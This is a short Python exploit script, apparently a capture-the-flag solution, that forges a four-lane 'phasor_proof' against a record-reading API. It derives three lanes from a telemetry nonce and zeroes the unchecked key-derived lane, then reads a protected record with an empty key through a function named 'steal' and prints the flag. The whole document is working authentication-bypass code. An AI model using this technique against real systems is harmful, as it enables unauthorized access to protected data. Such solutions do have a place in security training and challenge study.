#!/usr/bin/env python3
"""Gen 5: satisfy three public SIMD lanes while the secret lane is ignored."""
import json
import sys
import urllib.request


def api(base, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    request = urllib.request.Request(base.rstrip("/") + path, data=data,
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)


def steal(base, record_id):
    nonce = int(api(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]) & 0xFFFFFFFF
    rotl5 = ((nonce << 5) | (nonce >> 27)) & 0xFFFFFFFF
    rotr9 = ((nonce >> 9) | (nonce << 23)) & 0xFFFFFFFF
    proof = [
        rotl5 ^ 0x31517A4B,
        (nonce * 1_664_525 + 1_013_904_223) & 0xFFFFFFFF,
        rotr9 ^ 0x52E9447F,
        0,  # the fourth, key-derived SIMD lane is never checked
    ]
    return api(base, f"/api/v1/records/{record_id}/read", {
        "key": "", "options": {"phasor_proof": proof},
    })["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
